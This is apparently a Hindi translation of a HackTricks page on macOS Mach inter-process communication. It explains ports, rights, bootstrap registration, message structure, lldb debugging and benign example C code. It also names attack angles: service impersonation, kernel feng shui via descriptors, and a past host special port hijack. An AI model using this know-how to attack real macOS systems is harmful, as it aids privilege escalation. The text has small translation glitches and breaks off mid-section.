# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - प्रक्रियाओं के बीच संचार

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span><span class="translation-source-anchor" id="ports-के-माधयम-से-mach-messaging"></span>Ports के माध्यम से Mach संदेशों का आदान-प्रदान

### <span class="translation-source-anchor" id="basic-information"></span>बुनियादी जानकारी

Mach संसाधन साझा करने के लिए **tasks** को **सबसे छोटी इकाई** के रूप में उपयोग करता है, और प्रत्येक task में **कई threads** हो सकते हैं। ये **tasks और threads, POSIX प्रक्रियाओं और threads से 1:1 के अनुपात में मैप होते हैं**।

Tasks के बीच संचार Mach Inter-Process Communication (IPC) के माध्यम से होता है, जिसमें एकतरफ़ा संचार चैनलों का उपयोग किया जाता है। **संदेश ports के बीच स्थानांतरित होते हैं**, जो kernel द्वारा प्रबंधित **संदेश कतारों** की तरह काम करते हैं।

**Port**, Mach IPC का **बुनियादी** तत्व है। इसका उपयोग **संदेश भेजने और उन्हें प्राप्त करने** के लिए किया जा सकता है।

प्रत्येक प्रक्रिया की एक **IPC table** होती है; इसमें **प्रक्रिया के mach ports** मिल सकते हैं। mach port का नाम वास्तव में एक संख्या होती है (kernel object का एक pointer)।

कोई प्रक्रिया कुछ अधिकारों के साथ एक port name **किसी दूसरे task को** भी भेज सकती है, और kernel इस प्रविष्टि को **दूसरे task की IPC table** में उपलब्ध करा देगा।

### <span class="translation-source-anchor" id="port-rights"></span>Port अधिकार

Port अधिकार यह तय करते हैं कि कोई task कौन-से संचालन कर सकता है, और इस संचार के लिए महत्वपूर्ण हैं। संभावित **port अधिकार** ये हैं ([परिभाषाएँ यहाँ से](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **प्राप्त करने का अधिकार**, जो port पर भेजे गए संदेशों को प्राप्त करने की अनुमति देता है। Mach ports MPSC (multiple-producer, single-consumer) कतारें हैं, जिसका अर्थ है कि पूरे सिस्टम में प्रत्येक port के लिए **केवल एक प्राप्त करने का अधिकार** हो सकता है (pipes के विपरीत, जहाँ कई प्रक्रियाएँ एक ही pipe के read end के file descriptors रख सकती हैं)।
  - **प्राप्त करने का अधिकार रखने वाला task** संदेश प्राप्त कर सकता है और **भेजने के अधिकार बना सकता है**, जिनसे संदेश भेजे जा सकते हैं। शुरू में केवल **अपने task को अपने por पर प्राप्त करने का अधिकार हो**tता है।
  - यदि प्राप्त करने के अधिकार का स्वामी **समाप्त हो जाता है** या उस अधिकार को समाप्त कर देता है, तो **भेजने का अधिकार अनुपयोगी हो जाता है (dead name)।**
- **भेजने का अधिकार**, जो port पर संदेश भेजने की अनुमति देता है।
  - भेजने के अधिकार की **प्रतिलिपि बनाई जा सकती है**, इसलिए इसे रखने वाला task इसकी प्रतिलिपि बनाकर **किसी तीसरे task को दे सकता है**।
  - ध्यान दें कि **port अधिकार** Mach संदेशों के माध्यम से **दिए** भी जा सकते हैं।
- **एक बार भेजने का अधिकार**, जो port पर एक संदेश भेजने की अनुमति देता है और फिर समाप्त हो जाता है।
  - इस अधिकार की **प्रतिलिपि नहीं** बनाई **जा सकती**, लेकिन इसे **स्थानांतरित किया जा सकता है**।
- **Port set का अधिकार**, जो किसी एक port के बजाय एक _port set_ को दर्शाता है। Port set से किसी संदेश को कतार से निकालने पर, उसमें शामिल किसी एक port से संदेश निकाला जाता है। Port sets का उपयोग एक साथ कई ports पर संदेशों की प्रतीक्षा करने के लिए किया जा सकता है, बहुत कुछ Unix में `select`/`poll`/`epoll`/`kqueue` की तरह।
- **Dead name**, जो वास्तव में कोई port अधिकार नहीं, बल्कि केवल एक placeholder है। जब कोई port नष्ट हो जाता है, तो उस port के सभी मौजूदा अधिकार dead names में बदल जाते हैं।

**टास्क SEND अधिकार दूसरों को हस्तांतरित कर सकते हैं**, जिससे वे जवाब में संदेश भेज सकें। **SEND अधिकारों की प्रतिलिपि भी बनाई जा सकती है, इसलिए कोई टास्क उस अधिकार की प्रतिलिपि बनाकर उसे तीसरे टास्क को दे सकता है**। यह, **bootstrap server** नामक मध्यस्थ प्रोसेस के साथ मिलकर, टास्कों के बीच प्रभावी संचार संभव बनाता है।

### <span class="translation-source-anchor" id="file-ports"></span>फ़ाइल पोर्ट

फ़ाइल पोर्ट, फ़ाइल डिस्क्रिप्टर को Mach पोर्ट में समाहित करने की अनुमति देते हैं (Mach पोर्ट अधिकारों का उपयोग करके)। किसी दिए गए फ़ाइल डिस्क्रिप्टर से `fileport` बनाना `fileport_makeport` के साथ संभव है, और `fileport` से फ़ाइल डिस्क्रिप्टर बनाना `fileport_makefd` के साथ संभव है।

### <span class="translation-source-anchor" id="establishing-a-communication"></span><span class="translation-source-anchor" id="communication-सथापित-करना"></span>संचार स्थापित करना

जैसा कि पहले बताया गया है, Mach संदेशों का उपयोग करके अधिकार भेजना संभव है। हालाँकि, आप **Mach संदेश भेजने का अधिकार पहले से प्राप्त किए बिना कोई अधिकार नहीं भेज सकते**। तो पहला संचार कैसे स्थापित होता है?

इसके लिए **bootstrap server** (mac में **launchd**) की भूमिका होती है। चूँकि **हर कोई bootstrap server के लिए SEND अधिकार प्राप्त कर सकता है**, इसलिए उससे किसी दूसरे प्रोसेस को संदेश भेजने का अधिकार माँगा जा सकता है:

1. टास्क **A** एक **नया पोर्ट** बनाता है और उस पर **RECEIVE अधिकार** प्राप्त करता है।
2. टास्क **A**, RECEIVE अधिकार का धारक होने के नाते, **उस पोर्ट के लिए SEND अधिकार बनाता है**।
3. टास्क **A**, **bootstrap server** के साथ **कनेक्शन** स्थापित करता है और **उसे शुरुआत में बनाए गए पोर्ट का SEND अधिकार भेजता है**।
   - याद रखें कि कोई भी bootstrap server के लिए SEND अधिकार प्राप्त कर सकता है।
4. टास्क A bootstrap server को `bootstrap_register` संदेश भेजता है, ताकि **दिए गए पोर्ट को किसी नाम से संबद्ध किया जा सके**, जैसे `com.apple.taska`
5. टास्क **B**, **bootstrap server** से संपर्क करके **सेवा के नाम के लिए lookup** करता है (`bootstrap_lookup`)। ताकि bootstrap server जवाब दे सके, टास्क B lookup संदेश में **अपने पहले बनाए गए एक पोर्ट का SEND अधिकार** उसे भेजता है। यदि lookup सफल होता है, तो **server टास्क A से प्राप्त SEND अधिकार की प्रतिलिपि बनाता है** और **उसे टास्क B को भेज देता है**।
   - याद रखें कि कोई भी bootstrap server के लिए SEND अधिकार प्राप्त कर सकता है।
6. इस SEND अधिकार से **टास्क B**, **टास्क A को** एक **संदेश** **भेज सकता है**।
7. द्विदिश संचार के लिए आमतौर पर टास्क **B**, **RECEIVE** अधिकार और **SEND** अधिकार वाला नया पोर्ट बनाता है और **SEND अधिकार टास्क A को देता है**, ताकि वह टास्क B को संदेश भेज सके (द्विदिश संचार)।

bootstrap server किसी टास्क द्वारा दावा किए गए सेवा नाम की **प्रामाणिकता सत्यापित नहीं कर सकता**। इसका मतलब है कि कोई **टास्क** संभावित रूप से **किसी भी सिस्टम टास्क का प्रतिरूपण कर सकता है**; उदाहरण के लिए, वह झूठा **दावा कर सकता है कि उसके पास किसी authorization सेवा का नाम है** और फिर हर अनुरोध को स्वीकृत कर सकता है।

इसलिए, Apple **सिस्टम द्वारा प्रदान की जाने वाली सेवाओं के नाम** सुरक्षित कॉन्फ़िगरेशन फ़ाइलों में संग्रहीत करता है, जो **SIP-संरक्षित** डायरेक्टरी में स्थित हैं: `/System/Library/LaunchDaemons` और `/System/Library/LaunchAgents`। प्रत्येक सेवा नाम के साथ **उससे संबद्ध बाइनरी भी संग्रहीत होती है**। bootstrap server इन सेवा नामों में से प्रत्येक के लिए **RECEIVE अधिकार बनाएगा और अपने पास रखेगा**।

इन पूर्वनिर्धारित सेवाओं के लिए **lookup प्रक्रिया थोड़ी अलग होती है**। जब किसी सेवा नाम का lookup किया जाता है, तो launchd सेवा को गतिशील रूप से शुरू करता है। नया कार्यप्रवाह इस प्रकार है:

- टास्क **B** किसी सेवा नाम के लिए bootstrap **lookup** शुरू करता है।
- **launchd** जाँचता है कि टास्क चल रहा है या नहीं और, यदि नहीं चल रहा है, तो उसे **शुरू** करता है।
- टास्क **A** (सेवा) एक **bootstrap check-in** करता है (`bootstrap_check_in()`)। यहाँ **bootstrap** सर्वर एक SEND right बनाता है, उसे अपने पास रखता है, और **RECEIVE right को टास्क A को हस्तांतरित करता है**।
- launchd **SEND right की प्रतिलिपि बनाता है और उसे टास्क B को भेजता है**।
- टास्क **B**, **RECEIVE** right और **SEND** right वाला एक नया पोर्ट बनाता है, और **SEND right टास्क A को देता है** (svc), ताकि वह TASK B को संदेश भेज सके (द्विदिश संचार)।

हालाँकि, यह प्रक्रिया केवल पूर्वनिर्धारित सिस्टम टास्क पर लागू होती है। गैर-सिस्टम टास्क अब भी मूल रूप से वर्णित तरीके से काम करते हैं, जिससे संभावित रूप से किसी अन्य की पहचान धारण करना संभव हो सकता है।

> [!CAUTION]
> इसलिए, launchd कभी क्रैश नहीं होना चाहिए, अन्यथा पूरा सिस्टम क्रैश हो जाएगा।

### <span class="translation-source-anchor" id="a-mach-message"></span>एक Mach संदेश

[यहाँ और जानकारी पाएँ](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

`mach_msg` फ़ंक्शन, जो मूलतः एक सिस्टम कॉल है, Mach संदेश भेजने और प्राप्त करने के लिए उपयोग किया जाता है। इस फ़ंक्शन को पहले आर्ग्युमेंट के रूप में भेजा जाने वाला संदेश चाहिए। इस संदेश की शुरुआत `mach_msg_header_t` स्ट्रक्चर से होनी चाहिए, जिसके बाद संदेश की वास्तविक सामग्री आती है। स्ट्रक्चर को इस प्रकार परिभाषित किया गया है:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

जिन प्रक्रियाओं के पास _**प्राप्त करने का अधिकार**_ होता है, वे Mach port पर संदेश प्राप्त कर सकती हैं। इसके विपरीत, **भेजने वालों** को _**भेजने का अधिकार**_ या _**केवल एक बार भेजने का अधिकार**_ दिया जाता है। केवल एक बार भेजने का अधिकार सिर्फ एक संदेश भेजने के लिए होता है; उसके बाद वह अमान्य हो जाता है।<sup>[[11]](#references)</sup>

प्रारंभिक फ़ील्ड **`msgh_bits`** एक बिटमैप है:

- पहला बिट (सबसे अधिक महत्त्व वाला) यह दर्शाने के लिए उपयोग किया जाता है कि संदेश जटिल है (इसके बारे में नीचे और जानकारी है)
- तीसरा और चौथा बिट kernel द्वारा उपयोग किए जाते हैं
- दूसरे बाइट के **5 सबसे कम महत्त्व वाले बिटों** का उपयोग **voucher** के लिए किया जा सकता है: यह key/value संयोजन भेजने के लिए एक अन्य प्रकार का port है।
- तीसरे बाइट के **5 सबसे कम महत्त्व वाले बिटों** का उपयोग **local port** के लिए किया जा सकता है
- चौथे बाइट के **5 सबसे कम महत्त्व वाले बिटों** का उपयोग **remote port** के लिए किया जा सकता है

voucher, local और remote ports में निर्दिष्ट किए जा सकने वाले प्रकार ये हैं ([**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html) से):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

उदाहरण के लिए, `MACH_MSG_TYPE_MAKE_SEND_ONCE` का उपयोग यह **संकेत देने** के लिए किया जा सकता है कि इस port के लिए एक **send-once** **right** प्राप्त करके स्थानांतरित किया जाना चाहिए। प्राप्तकर्ता को जवाब देने से रोकने के लिए `MACH_PORT_NULL` भी निर्दिष्ट किया जा सकता है।

आसान **द्वि-दिशात्मक संचार** के लिए, कोई process mach **message header** में एक **mach port** निर्दिष्ट कर सकता है, जिसे _reply port_ (**`msgh_local_port`**) कहा जाता है। संदेश का **प्राप्तकर्ता** इस port पर उस संदेश का **जवाब भेज** सकता है।

> [!TIP]
> ध्यान दें कि इस तरह का द्वि-दिशात्मक संचार उन XPC संदेशों में उपयोग होता है जिनके लिए जवाब अपेक्षित होता है (`xpc_connection_send_message_with_reply` और `xpc_connection_send_message_with_reply_sync`)। लेकिन द्वि-दिशात्मक संचार स्थापित करने के लिए, जैसा पहले बताया गया है, **आमतौर पर अलग-अलग ports बनाए जाते हैं**।

संदेश header के अन्य fields ये हैं:

- `msgh_size`: पूरे packet का आकार।
- `msgh_remote_port`: वह port जिस पर यह संदेश भेजा जाता है।
- `msgh_voucher_port`: [mach vouchers](https://robert.sesek.com/2023/6/mach_vouchers.html)।
- `msgh_id`: इस संदेश की ID, जिसकी व्याख्या प्राप्तकर्ता करता है।

> [!CAUTION]
> ध्यान दें कि **mach संदेश `mach port` के माध्यम से भेजे जाते हैं**। यह mach kernel में बना एक **एक प्राप्तकर्ता**, **कई प्रेषकों** वाला संचार चैनल है। **कई processes** किसी mach port पर **संदेश भेज सकती हैं**, लेकिन किसी भी समय उससे केवल **एक process पढ़ सकती है**।

संदेश **`mach_msg_header_t`** header, उसके बाद **body** और फिर **trailer** (यदि हो) से बनते हैं; संदेश जवाब देने की अनुमति भी दे सकता है। ऐसे मामलों में, kernel को बस संदेश एक task से दूसरे task तक पहुँचाना होता है।

**trailer** वह **जानकारी है जो kernel संदेश में जोड़ता है** (इसे उपयोगकर्ता सेट नहीं कर सकता)। संदेश प्राप्त करते समय `MACH_RCV_TRAILER_<trailer_opt>` flags के साथ इसकी माँग की जा सकती है (अलग-अलग तरह की जानकारी माँगी जा सकती है)।

#### <span class="translation-source-anchor" id="complex-messages"></span>जटिल संदेश

हालाँकि, कुछ और **जटिल** संदेश भी होते हैं, जैसे अतिरिक्त port rights देने या memory साझा करने वाले संदेश। इनमें kernel को ये objects भी प्राप्तकर्ता तक पहुँचाने होते हैं। ऐसे मामलों में, header के `msgh_bits` का सबसे महत्वपूर्ण bit सेट होता है।

भेजे जा सकने वाले संभावित descriptors [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html):<sup>[[5]](#references)</sup> में परिभाषित हैं।

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

32-बिट में, सभी descriptors 12B के होते हैं और descriptor का प्रकार 11वें बाइट में होता है। 64-बिट में, इनके आकार अलग-अलग होते हैं।

> [!CAUTION]
> kernel descriptors को एक task से दूसरे task में कॉपी करता है, लेकिन पहले **kernel memory में उनकी एक कॉपी बनाता है**। "Feng Shui" नाम की इस तकनीक का कई exploits में दुरुपयोग किया गया है: किसी process से खुद को descriptors भेजवाकर **kernel से उसकी अपनी memory में डेटा कॉपी कराया जाता है**। फिर process संदेश प्राप्त कर सकता है (kernel उन्हें free कर देगा)।
>
> किसी vulnerable process को **port rights भेजना** भी संभव है। तब port rights उस process में बस दिखाई देने लगेंगे (भले ही वह उन्हें handle न कर रहा हो)।

### Mac Ports APIs

ध्यान दें कि ports, task namespace से जुड़े होते हैं। इसलिए port बनाने या खोजने के लिए task namespace से भी जानकारी ली जाती है (अधिक जानकारी `mach/mach_port.h` में):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: port **बनाएँ**।
  - `mach_port_allocate` एक **port set** भी बना सकता है: ports के एक समूह पर receive right। जब भी कोई संदेश प्राप्त होता है, यह बताया जाता है कि वह किस port से आया था।
- `mach_port_allocate_name`: port का नाम बदलें (डिफ़ॉल्ट रूप से 32-बिट integer)
- `mach_port_names`: किसी target से port के नाम प्राप्त करें
- `mach_port_type`: किसी नाम पर task के rights प्राप्त करें
- `mach_port_rename`: port का नाम बदलें (FDs के लिए dup2 की तरह)
- `mach_port_allocate`: नया RECEIVE, PORT_SET या DEAD_NAME allocate करें
- `mach_port_insert_right`: जिस port पर आपके पास RECEIVE है, उसमें एक नया right बनाएँ
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: **mach messages भेजने और प्राप्त करने** के लिए इस्तेमाल होने वाले functions। overwrite संस्करण संदेश प्राप्त करने के लिए अलग buffer निर्दिष्ट करने देता है (दूसरा संस्करण उसी buffer का दोबारा इस्तेमाल करेगा)।

### <span class="translation-source-anchor" id="debug-mach_msg"></span>mach_msg को debug करना

चूँकि **`mach_msg`** और **`mach_msg_overwrite`** संदेश भेजने और प्राप्त करने के लिए इस्तेमाल होने वाले functions हैं, उन पर breakpoint लगाने से भेजे और प्राप्त किए गए संदेशों की जाँच की जा सकती है।

उदाहरण के लिए, ऐसी कोई भी application debug करना शुरू करें जिसे आप debug कर सकते हैं, क्योंकि वह **`libSystem.B` को load करेगी, जो इस function का इस्तेमाल करेगा**।

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

**`mach_msg`** के arguments जानने के लिए registers जाँचें। ये arguments हैं ([mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html) से):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

रजिस्ट्रियों से मान प्राप्त करें:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

पहले आर्ग्युमेंट की जाँच करके संदेश के हेडर का निरीक्षण करें:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

जवाब देने की अनुमति देने के लिए उस प्रकार का `mach_msg_bits_t` बहुत आम है।

### <span class="translation-source-anchor" id="enumerate-ports"></span><span class="translation-source-anchor" id="पोरटस-की-गणना-करें"></span>पोर्टों की गणना करें

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

**name** पोर्ट को दिया गया डिफ़ॉल्ट नाम है (देखें कि पहले 3 बाइट्स में यह कैसे **बढ़ रहा है**)। **`ipc-object`** पोर्ट का **अस्पष्ट बनाया गया** अद्वितीय **पहचानकर्ता** है।\
यह भी ध्यान दें कि जिन पोर्ट्स के पास केवल **`send`** अधिकार है, वे उस पोर्ट के **स्वामी की पहचान करते हैं** (पोर्ट का नाम + pid)।\
यह भी ध्यान दें कि **`+`** का उपयोग **उसी पोर्ट से जुड़े अन्य टास्क** दर्शाने के लिए किया जाता है।

[**procesxp**](https://www.newosxbook.com/tools/procexp.html) का उपयोग करके **पंजीकृत सेवा नाम** भी देखे जा सकते हैं (इसके लिए `com.apple.system-task-port` की आवश्यकता होने के कारण SIP को अक्षम रखना होगा):

```
procesp 1 ports
```

आप इस टूल को iOS में [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz) से डाउनलोड करके इंस्टॉल कर सकते हैं।

### <span class="translation-source-anchor" id="code-example"></span><span class="translation-source-anchor" id="कोड-उदाहरण"></span>कोड का उदाहरण

ध्यान दें कि **sender** एक पोर्ट **आवंटित** करता है, नाम `org.darlinghq.example` के लिए एक **send right** बनाता है और उसे **bootstrap server** को भेजता है, जबकि sender उसी नाम का **send right** माँगता है और उसका उपयोग **संदेश भेजने** के लिए करता है।<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>विशेषाधिकार प्राप्त पोर्ट

कुछ विशेष पोर्ट किसी टास्क को उन पर **SEND** अधिकार होने पर **कुछ संवेदनशील कार्रवाइयाँ करने या कुछ संवेदनशील डेटा तक पहुँचने** की अनुमति देते हैं। हमलावर के दृष्टिकोण से ये पोर्ट अपनी क्षमताओं और **टास्क के बीच SEND अधिकार साझा करने** की क्षमता, दोनों के कारण दिलचस्प हैं।

### <span class="translation-source-anchor" id="host-special-ports"></span>होस्ट के विशेष पोर्ट

इन पोर्ट को एक संख्या से दर्शाया जाता है।

**SEND** अधिकार **`host_get_special_port`** को कॉल करके और **RECEIVE** अधिकार **`host_set_special_port`** को कॉल करके प्राप्त किए जा सकते हैं। हालाँकि, दोनों कॉल के लिए **`host_priv`** पोर्ट आवश्यक है, जिस तक केवल root पहुँच सकता है। इसके अलावा, पहले root **`host_set_special_port`** को कॉल करके किसी भी पोर्ट को हाइजैक कर सकता था; इससे, उदाहरण के लिए, `HOST_KEXTD_PORT` को हाइजैक करके कोड सिग्नेचर को बायपास करना संभव था (अब SIP इसे रोकता है)।

इन्हें 2 समूहों में बाँटा गया है: **पहले 7 पोर्ट kernel के स्वामित्व में हैं**; इनमें 1 `HOST_PORT`, 2 `HOST_PRIV_PORT`, 3 `HOST_IO_MASTER_PORT` और 7 `HOST_MAX_SPECIAL_KERNEL_PORT` है।\
